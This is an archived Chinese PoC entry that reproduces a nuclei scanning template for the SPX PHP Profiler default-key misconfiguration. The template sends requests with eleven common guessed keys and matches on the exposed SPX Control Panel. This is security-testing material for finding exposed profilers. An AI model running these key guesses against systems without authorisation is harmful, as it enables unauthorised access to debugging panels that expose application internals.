---
title: 'default-spx-key: SPX PHP Profiler - Default Key'
cve: ''
severity: 高危
type: ''
vendor: ''
product: SPX PHP Profiler
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/default-spx-key.yaml
biupoc_url: https://poc.biu.life/ti/mcUBai4QGQYbgS5Ki9NXBVOBpNzoYMpCPdakRKa9qVT0IOS6g6XNDEUuAuePU_rjUyDZYhh2tVYmwW5RfDLBkK8LHg
references:
- https://github.com/NoiseByNorthwest/php-spx
- https://rewardenv.readthedocs.io/en/latest/configuration/spx.html
- https://sandstorm.de/blog/posts/php-profiling-with-spx
- https://docs.warden.dev/configuration/phpspx.html
- https://packagist.org/packages/vairogs/spx-profiler
- https://phpmagazine.net/2021/03/php-spx-profiling-extension.html
- https://tideways.com/the-6-best-php-profilers
- https://s4e.io/tools/spx-php-profiler-security-misconfiguration-scanner
- https://docs.skpr.io/integrations/spx/
- https://herd.laravel.com/docs/macos/debugging/profiler
---

# default-spx-key: SPX PHP Profiler - Default Key

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mcUBai4QGQYbgS5Ki9NXBVOBpNzoYMpCPdakRKa9qVT0IOS6g6XNDEUuAuePU_rjUyDZYhh2tVYmwW5RfDLBkK8LHg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：SPX PHP Profiler
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SPX PHP profiler default spx key were discovered.

## PoC

```yaml
id: default-spx-key

info:
  name: SPX PHP Profiler - Default Key
  author: vagnerd
  severity: high
  description: |
    SPX PHP profiler default spx key were discovered.
  remediation: |
    - https://github.com/NoiseByNorthwest/php-spx#security-concern
  reference:
    - https://github.com/NoiseByNorthwest/php-spx
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    verified: true
    max-request: 11
  tags: spx-php,debug,misconfig,spx,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/?SPX_KEY={{api_key}}&SPX_UI_URI=/"

    attack: batteringram
    payloads:
      api_key:
        - dev
        - devel
        - stg
        - stag
        - staging
        - prd
        - prod
        - production
        - test
        - testing
        - spx
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<title>SPX Control Panel</title>'
          - 'SPX_ENABLED'
          - "Configuration"
        condition: and

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502203d46d1ced3e1dac8ca9b8eb2520ab0eabaa4f2f9c9a237219093d1586e8835900221008a3e4f8cbb19af20ac468f0153fa45e10aaa18e4b66d1ef84e8a0c240f0b37cd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_default-spx-key-spx-php-profiler-default-key.yaml`](../../pocs/2025/2025_default-spx-key-spx-php-profiler-default-key.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/default-spx-key.yaml
- https://github.com/NoiseByNorthwest/php-spx
- https://rewardenv.readthedocs.io/en/latest/configuration/spx.html
- https://sandstorm.de/blog/posts/php-profiling-with-spx
- https://docs.warden.dev/configuration/phpspx.html
- https://packagist.org/packages/vairogs/spx-profiler
- https://phpmagazine.net/2021/03/php-spx-profiling-extension.html
- https://tideways.com/the-6-best-php-profilers
- https://s4e.io/tools/spx-php-profiler-security-misconfiguration-scanner
- https://docs.skpr.io/integrations/spx/
- https://herd.laravel.com/docs/macos/debugging/profiler
